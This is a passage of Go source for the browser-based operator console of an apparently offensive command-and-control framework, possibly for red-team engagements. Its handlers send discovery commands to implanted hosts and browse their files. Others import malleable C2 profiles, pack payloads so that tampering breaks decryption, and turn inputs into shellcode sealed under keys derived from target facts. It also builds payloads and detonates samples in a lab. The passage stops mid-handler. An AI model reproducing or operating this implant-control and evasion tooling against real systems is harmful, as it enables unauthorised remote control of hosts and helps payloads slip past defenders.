package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"internal/sync-mesh/pkg/adsight"
	"internal/sync-mesh/pkg/attack"
	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/bluecheck"
	"internal/sync-mesh/pkg/bof/armory"
	"internal/sync-mesh/pkg/bof/sleepmaskbof"
	"internal/sync-mesh/pkg/bof/vncbof"
	"internal/sync-mesh/pkg/discovery"
	"internal/sync-mesh/pkg/engagement"
	"internal/sync-mesh/pkg/evasion"
	"internal/sync-mesh/pkg/fritter"
	"internal/sync-mesh/pkg/packer"
	"internal/sync-mesh/pkg/rdpclient"
	"internal/sync-mesh/pkg/rdpview"
	"internal/sync-mesh/pkg/shellcode"
	"internal/sync-mesh/pkg/tdc"
	"internal/sync-mesh/pkg/tui"
	"internal/sync-mesh/pkg/vncview"
	"internal/sync-mesh/static"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

// graphPage returns the operator-console HTML with the RaccShells / RaccDrop
// offline generators inlined. Their go:embed'd bytes are base64-injected into
// two placeholder tokens in graph.gohtml, so the Initial Access card renders
// them via an iframe `srcdoc` — self-contained, with NO /tools/* request needed
// to embed them (the go:embed'd HTML stays the single source of truth; a
// re-fetch via scripts/build/fetch-initial-access-assets.sh is reflected on the
// next build). The page is otherwise served as raw bytes (never html/template),
// and base64 carries no HTML-special chars, so this is a plain byte substitution
// that cannot corrupt the surrounding markup. Computed once.
var (
	graphPageOnce  sync.Once
	graphPageBytes []byte
)

// webText prepares an operator-local command's output for the browser. Those
// functions colour for a TERMINAL with tui.*, and the console renders text, so the
// escapes arrive as literal "[90m" noise — it had been doing that for `lots` all
// along, and was caught by screenshotting `hook start`. The console applies its own
// colouring in renderCommandOutput(), so plain text is what it wants.
func webText(s string) string { return stripANSI(s) }

// nodeDetailsFromInfo splits a peer's `info` reply (format "Key:   value\n")
// into the fields the node-details panel shows, and files the domain sighting
// the same reply carries. The reply is the one the console already fetched:
// nothing extra is sent to learn the domain.
func nodeDetailsFromInfo(nodeID, resp string) map[string]string {
	noteADSightings(adsight.FromInfo(nodeID, resp))

	result := map[string]string{}
	for _, line := range strings.Split(resp, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		parts := strings.SplitN(line, ":", 2)
		if len(parts) == 2 {
			key := strings.TrimSpace(strings.ToLower(parts[0]))
			val := strings.TrimSpace(parts[1])
			switch key {
			case "os/arch":
				result["os"] = val
			case "hostname":
				result["hostname"] = val
			case "username":
				result["username"] = val
			case "elevated":
				result["elevated"] = val
			case "pid":
				result["pid"] = val
			case "cwd":
				result["cwd"] = val
			case "bofloader":
				// "true"/"false" — whether the peer's build has the in-memory
				// BOF loader compiled in. The UI gates the VNC viewer and other
				// loader-only actions on this so they aren't dispatched to a
				// CGO_ENABLED=0 peer that can't act (it would only reply
				// "loader not compiled" and never dial back).
				result["bofloader"] = val
			case "domain":
				// "<name> (<how>)" — passed through as the peer said it so the
				// UI can show how the domain was read. The graph's node comes
				// from the sighting store, which has judged the name.
				result["domain"] = val
			case "profile":
				// Which capability profile this implant was BUILT with. Shown by
				// the panel beside Caps; both keys are load-bearing.
				result["profile"] = val
			case "caps":
				result["caps"] = val
			case "selfmd5", "selfsha1", "selfsha256":
				// The three forms a defender's feeds are keyed on: SHA-256 for
				// VirusTotal and the BlueCheck inventory, SHA-1 and MD5 for
				// AV/YARA rules. The panel shows them because the operator
				// reading a node's details is the person who would compare one
				// against a feed by hand; the handler separately uses the
				// SHA-256 to resolve the peer's language for the topology chip.
				result[key] = strings.ToLower(val)
			}
		}
	}
	return result
}

func graphPage() []byte {
	graphPageOnce.Do(func() {
		p := static.GraphHTML
		p = bytes.Replace(p, []byte("__IA_RACCSHELLS_B64__"),
			[]byte(base64.StdEncoding.EncodeToString(static.RaccShellsHTML)), 1)
		p = bytes.Replace(p, []byte("__IA_RACCDROP_B64__"),
			[]byte(base64.StdEncoding.EncodeToString(static.RaccDropHTML)), 1)
		graphPageBytes = p
	})
	return graphPageBytes
}

func graphOn() {
	if graphServer != nil {
		fmt.Println(tui.Info("Graph server already running"))
		return
	}

	// Find available port. $RD_GRAPH_PORT pins it, which is opt-in on purpose:
	// a random port is the right default for an operator console, but anything
	// that has to BRIDGE or BOOKMARK this UI needs a stable one, and the only
	// workaround before this was a socat bridge — so on a host without socat
	// the port changed on every restart and every saved link went dead.
	//
	// A pinned port that is already taken is an ERROR, not a reason to pick
	// another: silently landing elsewhere is exactly the behaviour that made
	// the random port a problem.
	addr := "127.0.0.1:0"
	if p := strings.TrimSpace(os.Getenv("RD_GRAPH_PORT")); p != "" {
		addr = "127.0.0.1:" + p
	}
	listener, err := net.Listen("tcp", addr)
	if err != nil {
		fmt.Println("Failed to start server:", err)
		if addr != "127.0.0.1:0" {
			fmt.Printf("  $RD_GRAPH_PORT pinned %s; it is in use. Unset it to take a random port.\n", addr)
		}
		return
	}
	graphServer = listener
	port := listener.Addr().(*net.TCPAddr).Port
	url := fmt.Sprintf("http://127.0.0.1:%d", port)

	// Setup HTTP handlers
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		// The UI is embedded (go:embed) and re-baked on every controller
		// rebuild. Without this, the browser heuristically caches the ~1 MB
		// page and a soft reload serves the OLD UI after a rebuild/redeploy —
		// which looks like "my fix didn't take". Loopback-only, so no-store is free.
		w.Header().Set("Cache-Control", "no-store, must-revalidate")
		w.Write(graphPage())
	})
	mux.HandleFunc("/topology", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Header().Set("Cache-Control", "no-store, must-revalidate")
		w.Write(static.TopologyHTML)
	})
	mux.HandleFunc("/api/topology", func(w http.ResponseWriter, r *http.Request) {
		data, err := client.Send("topology")
		if err != nil {
			http.Error(w, err.Error(), 500)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(data))
	})
	mux.HandleFunc("/api/node-details", func(w http.ResponseWriter, r *http.Request) {
		nodeID := r.URL.Query().Get("id")
		if nodeID == "" {
			http.Error(w, `{"error":"missing id parameter"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")

		// Send "info" command to the target node via the agent
		cmdID, err := client.Send("send", nodeID, "info")
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "failed to send command: " + err.Error()})
			return
		}
		// Audit the auto-dispatched host-info probe. Opening a node's details
		// sends `info` to the peer; without this it left no trail and no TTP tag
		// (T1082/T1033) even though it is a real discovery action on the target.
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, nodeID, "info", "node-details")
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}

		// Wait for the async response
		resp, err := client.WaitAsync(cmdID, 8*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout waiting for response"})
			return
		}

		// Learn this peer's binary hash from the reply the operator just caused.
		// NOTHING EXTRA IS SENT: this is the same `info` the panel asked for, and
		// the hash is what lets the topology chip say which implementation this
		// peer runs. It is kept in RAM only and never written to
		// peerBinaryHashes, which is BlueCheck's auto-morph targeting set.
		recordPeerSelfHash(nodeID, parseSelfSHA256(resp))

		json.NewEncoder(w).Encode(nodeDetailsFromInfo(nodeID, resp))
	})

	mux.HandleFunc("/files", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Write(static.FileBrowserHTML)
	})
	// SMB Browser (Tools ▾): left SMB pane ↔ right operator/peer FS pane + copy.
	// The SMB side is backed by /api/smb/* (see smbweb.go); the FS side reuses the
	// File Browser's /api/ls|download|upload|mkdir|writefile routes.
	mux.HandleFunc("/smb", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Write(static.SmbBrowserHTML)
	})
	// Module T — Evasion Profile Builder UI (client-side profile builder; the
	// generated profile JSON is fed to kitgen by the operator).
	mux.HandleFunc("/evasion", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Write(static.EvasionHTML)
	})
	// The guided relay posture page is NOT here, deliberately: /rly, its step
	// feed and its plan endpoint are registered together by
	// registerRlyHandlers (rlysteps.go), below with the other register* calls.
	// One surface, one wiring path — and a page route inside this closure
	// cannot be served into a test recorder, which is why none of the pages
	// above has a test.

	// Initial Access (Tools ▾): the two self-contained, offline HTML generators
	// served as their own pages (embedded via go:embed, checked-in fallback,
	// refreshed non-fatally by scripts/build/fetch-initial-access-assets.sh).
	mux.HandleFunc("/tools/raccshells", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Header().Set("Cache-Control", "no-store, must-revalidate")
		w.Write(static.RaccShellsHTML)
	})
	mux.HandleFunc("/tools/raccdrop", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Header().Set("Cache-Control", "no-store, must-revalidate")
		w.Write(static.RaccDropHTML)
	})
	// POST /api/evasion/malleable/import {text}  → NetworkConfig + an account of
	//      every directive that could NOT be represented, by name and with the
	//      reason. Loopback-only like the rest of the console.
	// POST /api/evasion/malleable/export {name, network} → profile text.
	//
	// The two formats overlap only partly: a malleable profile is a LANGUAGE
	// whose transform blocks say where the beacon's data lives, and this
	// transport has its own framing. So the import translates the identity layer
	// and REPORTS the rest instead of claiming compatibility.
	mux.HandleFunc("/api/evasion/malleable/import", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			w.WriteHeader(http.StatusMethodNotAllowed)
			json.NewEncoder(w).Encode(map[string]string{"error": "POST"})
			return
		}
		var body struct {
			Text string `json:"text"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			w.WriteHeader(http.StatusBadRequest)
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		if strings.TrimSpace(body.Text) == "" {
			w.WriteHeader(http.StatusBadRequest)
			json.NewEncoder(w).Encode(map[string]string{"error": "paste a malleable C2 profile first"})
			return
		}
		imp, err := evasion.ImportMalleable(body.Text)
		if err != nil {
			// A syntax error is reported as such rather than yielding a
			// half-read profile — see the package tests.
			w.WriteHeader(http.StatusBadRequest)
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(imp)
	})

	mux.HandleFunc("/api/evasion/malleable/export", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			w.WriteHeader(http.StatusMethodNotAllowed)
			json.NewEncoder(w).Encode(map[string]string{"error": "POST"})
			return
		}
		var body struct {
			Name    string                `json:"name"`
			Network evasion.NetworkConfig `json:"network"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			w.WriteHeader(http.StatusBadRequest)
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{
			"text": evasion.ExportMalleable(body.Name, body.Network),
		})
	})

	// GET /api/evasion/profiles — the built-in presets (name -> full Profile), so
	// the UI can populate its preset dropdown and knobs from the real pkg/evasion
	// definitions rather than a hand-copied duplicate.
	mux.HandleFunc("/api/evasion/profiles", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		profiles := map[string]*evasion.Profile{}
		for _, name := range evasion.Names() {
			if p, err := evasion.Get(name); err == nil {
				profiles[name] = p
			}
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"names":    evasion.Names(),
			"profiles": profiles,
		})
	})
	// GET /api/evasion/shellcode/info — the catalogues for the shellcode section:
	// output formats (numbered as Fritter numbers them), the environmental facts
	// a key can be derived from, the honesty notes, and whether an
	// operator-supplied Fritter is reachable from this host.
	//
	// The Fritter probe is part of THIS response rather than its own endpoint
	// because the card needs both answers before it can render anything useful:
	// without a fritter there is no PIC generation to offer, and the warning
	// about per-build constants has to be visible before the first build, not
	// after it.
	mux.HandleFunc("/api/evasion/shellcode/info", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"formats": shellcode.Formats(),
			"facts":   shellcode.Facts(),
			"notes":   shellcode.Notes(),
			"fritter": fritter.Probe(r.Context()),
			"exits":   fritter.ExitModes(),
			"entropy": fritter.EntropyLevels(),
		})
	})

	// POST /api/evasion/pack — wrap a payload into a launcher whose decryption
	// key is derived from the launcher's OWN BYTES (the idea is pakkero's).
	//
	// WHAT THIS IS AND IS NOT, because the word "packer" invites the wrong
	// assumption: patching the launcher breaks decryption, which defeats the
	// standard move of NOPing out a check and running it anyway. It is NOT
	// confidentiality — anyone holding the file can hash the prefix, derive the
	// key and decrypt offline without running it. The response carries that
	// sentence so a card cannot show the feature without it.
	mux.HandleFunc("/api/evasion/pack", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		fail := func(code int, msg string) {
			w.WriteHeader(code)
			json.NewEncoder(w).Encode(map[string]string{"error": msg})
		}
		if r.Method != http.MethodPost {
			fail(http.StatusMethodNotAllowed, "POST")
			return
		}
		var req struct {
			LauncherB64 string `json:"launcherB64"`
			PayloadB64  string `json:"payloadB64"`
			Offset      int    `json:"offset"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			fail(http.StatusBadRequest, "invalid JSON: "+err.Error())
			return
		}
		launcher, lerr := base64.StdEncoding.DecodeString(strings.TrimSpace(req.LauncherB64))
		payload, perr := base64.StdEncoding.DecodeString(strings.TrimSpace(req.PayloadB64))
		if lerr != nil || len(launcher) == 0 {
			fail(http.StatusBadRequest, "no launcher supplied (launcherB64) — this packs a payload "+
				"INTO a launcher you bring; it does not generate one")
			return
		}
		if perr != nil || len(payload) == 0 {
			fail(http.StatusBadRequest, "no payload supplied (payloadB64)")
			return
		}
		res, err := packer.Pack(launcher, payload, req.Offset)
		if err != nil {
			fail(http.StatusBadRequest, err.Error())
			return
		}
		// VERIFIED BEFORE IT IS HANDED OVER. Unpacking our own output here costs
		// milliseconds and turns "the container is probably fine" into a fact —
		// a packed artefact that does not open is discovered on the target
		// otherwise, which is the worst possible place.
		if back, uerr := packer.Unpack(res.Bytes, res.Offset); uerr != nil {
			fail(http.StatusInternalServerError, "packer: the container did not round-trip on this "+
				"host, so it was NOT returned: "+uerr.Error())
			return
		} else if len(back) != res.PlainLen {
			fail(http.StatusInternalServerError, "packer: the round trip returned the wrong length")
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"ok":          true,
			"dataB64":     base64.StdEncoding.EncodeToString(res.Bytes),
			"bytes":       len(res.Bytes),
			"offset":      res.Offset,
			"launcherLen": res.LauncherLen,
			"headPad":     res.HeadPad,
			"payloadLen":  res.PayloadLen,
			"tailPad":     res.TailPad,
			"plainLen":    res.PlainLen,
			"compLen":     res.CompLen,
			"sizeNotes":   res.Notes,
			"notes":       packer.Notes(),
			// The launcher needs this baked in to find its own payload.
			"bakeHint":  fmt.Sprintf("-ldflags \"-X main.packOffset=%d\"", res.Offset),
			"roundTrip": "verified on this host: the container was unpacked again before it was returned",
		})
	})

	// POST /api/evasion/shellcode — the one endpoint for both steps, because
	// they are one operator action: optionally turn an input into PIC with
	// Fritter, optionally seal it under a key derived from target facts, and
	// render it in the requested format.
	//
	//	{ mode: "passthrough"|"fritter", scB64?, inputB64?, inputName?,
	//	  args?, class?, method?, runtime?, unicode?, thread?, exit?, entropy?,
	//	  keepHeaders?, decoy?,
	//	  seal?: { kinds:[...], values:{kind:value} },
	//	  format?, varName? }
	mux.HandleFunc("/api/evasion/shellcode", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			w.WriteHeader(http.StatusMethodNotAllowed)
			json.NewEncoder(w).Encode(map[string]string{"error": "POST"})
			return
		}
		var req struct {
			Mode      string `json:"mode"`
			SCB64     string `json:"scB64"`
			InputB64  string `json:"inputB64"`
			InputName string `json:"inputName"`

			Args        string `json:"args"`
			Class       string `json:"class"`
			Method      string `json:"method"`
			Runtime     string `json:"runtime"`
			Unicode     bool   `json:"unicode"`
			Thread      bool   `json:"thread"`
			Exit        int    `json:"exit"`
			Entropy     int    `json:"entropy"`
			KeepHeaders bool   `json:"keepHeaders"`
			Decoy       string `json:"decoy"`

			Seal *struct {
				Kinds  []string          `json:"kinds"`
				Values map[string]string `json:"values"`
			} `json:"seal"`

			Format  string `json:"format"`
			VarName string `json:"varName"`
		}
		fail := func(code int, msg string) {
			w.WriteHeader(code)
			json.NewEncoder(w).Encode(map[string]string{"error": msg})
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			fail(http.StatusBadRequest, "invalid JSON: "+err.Error())
			return
		}

		var sc []byte
		var argv []string
		var toolSays string

		switch strings.ToLower(strings.TrimSpace(req.Mode)) {
		case "fritter":
			in, err := base64.StdEncoding.DecodeString(strings.TrimSpace(req.InputB64))
			if err != nil || len(in) == 0 {
				fail(http.StatusBadRequest, "fritter mode needs an input file (inputB64)")
				return
			}
			tc := fritter.Probe(r.Context())
			res, err := fritter.Generate(r.Context(), tc, fritter.Options{
				Input: in, InputName: req.InputName, Args: req.Args,
				Class: req.Class, Method: req.Method, Runtime: req.Runtime,
				Unicode: req.Unicode, Thread: req.Thread,
				Exit: fritter.ExitMode(req.Exit), Entropy: fritter.Entropy(req.Entropy),
				KeepHeaders: req.KeepHeaders, Decoy: req.Decoy,
			})
			if err != nil {
				fail(http.StatusBadGateway, err.Error())
				return
			}
			sc, argv, toolSays = res.Shellcode, res.Argv, res.Report
		default: // passthrough: the operator already has shellcode
			b, err := base64.StdEncoding.DecodeString(strings.TrimSpace(req.SCB64))
			if err != nil || len(b) == 0 {
				fail(http.StatusBadRequest, "no shellcode supplied (scB64) — BYO, or switch to fritter mode")
				return
			}
			sc = b
		}

		raw := len(sc)
		out := map[string]interface{}{
			"ok":       true,
			"rawBytes": raw,
			"notes":    shellcode.Notes(),
		}
		if len(argv) > 0 {
			// Reported so the operator can record what produced this. NOT
			// replayable: the input path was a temporary file that is already
			// gone, which the UI says.
			out["argv"] = argv
			out["toolOutput"] = toolSays
		}

		if req.Seal != nil && len(req.Seal.Kinds) > 0 {
			kinds := make([]shellcode.FactKind, 0, len(req.Seal.Kinds))
			for _, k := range req.Seal.Kinds {
				kinds = append(kinds, shellcode.FactKind(k))
			}
			values := map[shellcode.FactKind]string{}
			for k, v := range req.Seal.Values {
				values[shellcode.FactKind(k)] = v
			}
			sealed, err := shellcode.Seal(sc, kinds, values)
			if err != nil {
				fail(http.StatusBadRequest, err.Error())
				return
			}
			sc = sealed.Blob
			out["sealed"] = true
			out["strength"] = shellcode.Strength(kinds, values)
			// The normalised values are echoed back so the operator can SEE
			// what the key was actually derived from. A trailing dot or a
			// long-vs-short hostname is the difference between a delivery and
			// nothing, and it is invisible otherwise.
			norm := map[string]string{}
			for _, k := range kinds {
				norm[string(k)] = shellcode.NormaliseFact(k, values[k])
			}
			out["normalised"] = norm
		}

		rendered, err := shellcode.Render(sc, shellcode.Format(req.Format), req.VarName)
		if err != nil {
			fail(http.StatusBadRequest, err.Error())
			return
		}
		out["outBytes"] = len(sc)
		out["format"] = req.Format
		// Raw bytes go back as base64 so the browser can download them; the text
		// formats go back as text so they can be shown and copied.
		if shellcode.Format(strings.ToLower(req.Format)) == shellcode.FormatBin || req.Format == "" {
			out["dataB64"] = base64.StdEncoding.EncodeToString(sc)
		} else {
			out["text"] = rendered
		}
		json.NewEncoder(w).Encode(out)
	})

	// POST /api/evasion/analyze — body {"profile": <Profile>, "goos": "linux"}.
	// Returns the canonical pretty-printed profile JSON, the honest RestGaps for
	// the target OS, and an advisory validation error (never fatal for preview).
	mux.HandleFunc("/api/evasion/analyze", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		var req struct {
			Profile evasion.Profile `json:"profile"`
			GOOS    string          `json:"goos"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "decode: " + err.Error()})
			return
		}
		if req.GOOS == "" {
			req.GOOS = "linux"
		}
		pretty, encErr := req.Profile.Encode()
		if encErr != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "encode: " + encErr.Error()})
			return
		}
		validationErr := ""
		if err := req.Profile.Validate(); err != nil {
			validationErr = err.Error()
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"json":            string(pretty),
			"restgaps":        req.Profile.RestGaps(req.GOOS),
			"validationError": validationErr,
			"lint":            req.Profile.Network.Lint(),
			"rascalFlags":     req.Profile.Network.RascalFlags(),
		})
	})
	// POST /api/evasion/burp2profile — body {"raw": "<raw HTTP request>"}.
	// Parses a request copied out of Burp Suite and maps its HTTP identity
	// (poll_url/SNI, User-Agent → inferred tls_hello, remaining headers) into a
	// NetworkConfig the UI merges over the form. Returns honest notes about what
	// was extracted or could not be represented; a non-request paste is an error.
	mux.HandleFunc("/api/evasion/burp2profile", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		var req struct {
			Raw string `json:"raw"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "decode: " + err.Error()})
			return
		}
		nc, notes, err := evasion.NetworkFromBurp(req.Raw)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"network": nc,
			"notes":   notes,
		})
	})

	// Evasion Builder live "Execute" build — pipeline stream + artifact download
	// (buildapi.go / buildengine.go). Turns the builder's kitgen command into a
	// real, streamed payload build with a parametrizable engine.
	registerBuildHandlers(mux)
	registerCrawlHandlers(mux)      // Recon ▸ Attack Surface: subfinder / spider / katana
	registerK8sHandlers(mux)        // Kubernetes attack-path engine (pkg/k8srecon → pkg/k8sgraph)
	registerADHandlers(mux)         // AD Explorer: directory browse + the preset hunt library
	registerADSightingHandlers(mux) // AD domains the mesh noticed passively, for the graph (RAM only)
	registerImplLangHandlers(mux)   // Go/Rust language marks for the graph (reads only; sends nothing)
	registerWeblogHandlers(mux)     // web access-log traffic analysis + the C2 redirector sentry
	registerRiderHandlers(mux)      // Session Rider: a driven local Chrome with a throwaway profile + measured egress

	// The guided relay posture: the /rly page, its step feed and its plan
	// endpoint (rlysteps.go + rlyplan.go). The four steps live in ONE table in
	// Go, the terminal REPL renders it through `rly step`, and the page renders
	// the feed's bytes — so the two surfaces have no copy between them to
	// drift. The page route is here rather than beside /evasion above so the
	// whole surface has one wiring path and the page can be tested.
	registerRlyHandlers(mux)

	// The preset link's schema (presetlink.go): the allowlist, the schema
	// version, the two relay vocabularies and the account of what a link
	// carries — everything the Evasion Builder needs in order to READ a link it
	// was opened with, so the page holds no copy of any of it. There is no
	// endpoint that RESOLVES a link: the posture is in the fragment and the
	// decode happens in the browser, which is what keeps it out of this
	// controller's logs.
	registerPresetLinkHandlers(mux)

	// On-demand TLS-intercept viewer (intercept.go): /api/intercept/viewer starts
	// the loopback plaintext viewer + returns its tokened URL for the Tools ▾ menu.
	registerInterceptHandlers(mux)

	// Log Explorer (logexplorer.go): operator-side viewer for the `logtap` host-
	// telemetry plane (ETW / Unified-Logging / journald). Streams normalized rows
	// over SSE with inline credential/hash/IOC/threat-intel marking + a filterable
	// Findings panel. Controller-side only — the rascal ships opaque envelopes.
	registerLogExplorerHandlers(mux)

	// BOF Designer — in-browser BOF source editor → local compile (zig cc / entc) →
	// OPSEC lint → Private Armory (bofdesigner.go / bofdesignerapi.go). Controller-
	// side, loopback-only; not a peer command.
	registerBofDesignerHandlers(mux)

	// --- Crackcoon (Transportable Detonation Chamber) ------------------------
	// Operator-local, exactly like the `crackcoon` REPL command (controller/
	// crackcoon.go) and the external-tool runner: these handlers run in the
	// controller process and talk to the operator's OWN detonation lab (a VM),
	// never the mesh. The lab web API has no auth by design, so the base URL is
	// treated as trusted and only ever supplied by the operator (query/form or
	// the compile/start-time TDC_URL default). The UI keeps the whole feature
	// behind a Settings toggle so it only appears once the operator has stood the
	// TDC VM up and is aware of the prerequisite.
	crackcoonURLOf := func(r *http.Request) string {
		if u := strings.TrimSpace(r.FormValue("url")); u != "" {
			return u
		}
		if u := strings.TrimSpace(r.URL.Query().Get("url")); u != "" {
			return u
		}
		return crackcoonURL
	}

	// GET /api/crackcoon/status?url= — lab service health grid.
	mux.HandleFunc("/api/crackcoon/status", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		c := tdc.NewClient(crackcoonURLOf(r))
		ctx, cancel := context.WithTimeout(r.Context(), 10*time.Second)
		defer cancel()
		st, err := c.Status(ctx)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]interface{}{"online": false, "url": c.BaseURL, "error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"online": true, "url": c.BaseURL, "status": st})
	})

	// POST /api/crackcoon/detonate — multipart {file, target, url?}. Uploads the
	// payload to the lab and returns the submission record (file_info + the poll
	// keys). The browser then polls /api/crackcoon/results. Two-step mirrors the
	// TDC's own async model and keeps each request short.
	mux.HandleFunc("/api/crackcoon/detonate", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			http.Error(w, `{"error":"POST only"}`, 405)
			return
		}
		// Cap the in-memory upload at 64 MiB (parity with the file-transfer arms).
		if err := r.ParseMultipartForm(64 << 20); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "parse upload: " + err.Error()})
			return
		}
		file, hdr, err := r.FormFile("file")
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "no file provided"})
			return
		}
		defer file.Close()
		target := strings.ToLower(strings.TrimSpace(r.FormValue("target")))
		if target == "" {
			target = "both"
		}
		if !tdc.ValidTargets[target] {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid target (want agent|litterbox|both)"})
			return
		}
		c := tdc.NewClient(crackcoonURLOf(r))
		ctx, cancel := context.WithTimeout(r.Context(), 4*time.Minute)
		defer cancel()
		sr, err := c.SubmitReader(ctx, hdr.Filename, file, target)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		// Audit + loud-op, matching the REPL path (no secrets — just what/where).
		if auditLog != nil {
			auditLog.Log(audit.EventExternalTool, "", "crackcoon "+sr.FileInfo.Name,
				"tdc="+c.BaseURL+" target="+target+" via=web")
		}
		recordLoudOp("crackcoon detonate " + sr.FileInfo.Name + " (target=" + target + ", web)")
		json.NewEncoder(w).Encode(map[string]interface{}{"submit": sr, "url": c.BaseURL})
	})

	// GET /api/crackcoon/results?sha256=&pid=&litterbox_hash=&filename=&url= —
	// one poll of the combined detonation feed (verdict + ready + findings).
	mux.HandleFunc("/api/crackcoon/results", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		c := tdc.NewClient(crackcoonURLOf(r))
		q := r.URL.Query()
		ctx, cancel := context.WithTimeout(r.Context(), 15*time.Second)
		defer cancel()
		res, err := c.Poll(ctx, tdc.PollParams{
			SHA256:        q.Get("sha256"),
			PID:           q.Get("pid"),
			LitterboxHash: q.Get("litterbox_hash"),
			Filename:      q.Get("filename"),
		})
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(res)
	})

	mux.HandleFunc("/api/ls", func(w http.ResponseWriter, r *http.Request) {
		peerID := r.URL.Query().Get("id")
		path := r.URL.Query().Get("path")
		if peerID == "" {
			http.Error(w, `{"error":"missing id parameter"}`, 400)
			return
		}
		if path == "" {
			path = "."
		}
		w.Header().Set("Content-Type", "application/json")
		if peerID == controllerFSNode {
			res, err := localLs(path)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			json.NewEncoder(w).Encode(res)
			return
		}
		cmdID, err := client.Send("send", peerID, "lsjson "+path)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout"})
			return
		}
		w.Write([]byte(resp))
	})
	mux.HandleFunc("/api/pwd", func(w http.ResponseWriter, r *http.Request) {
		peerID := r.URL.Query().Get("id")
		if peerID == "" {
			http.Error(w, `{"error":"missing id parameter"}`, 400)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		if peerID == controllerFSNode {
			wd, err := os.Getwd()
			if err != nil || wd == "" {
				wd = "/"
			}
			json.NewEncoder(w).Encode(map[string]string{"path": wd})
			return
		}
		cmdID, err := client.Send("send", peerID, "pwd")
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		resp, err := client.WaitAsync(cmdID, 10*time.Second)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "timeout"})
			return
		}
		json.NewEncoder(w).Encode(map[string]string{"path": strings.TrimSpace(resp)})
	})
	mux.HandleFunc("/api/cd", func(w http.ResponseWriter, r *http.Request) {
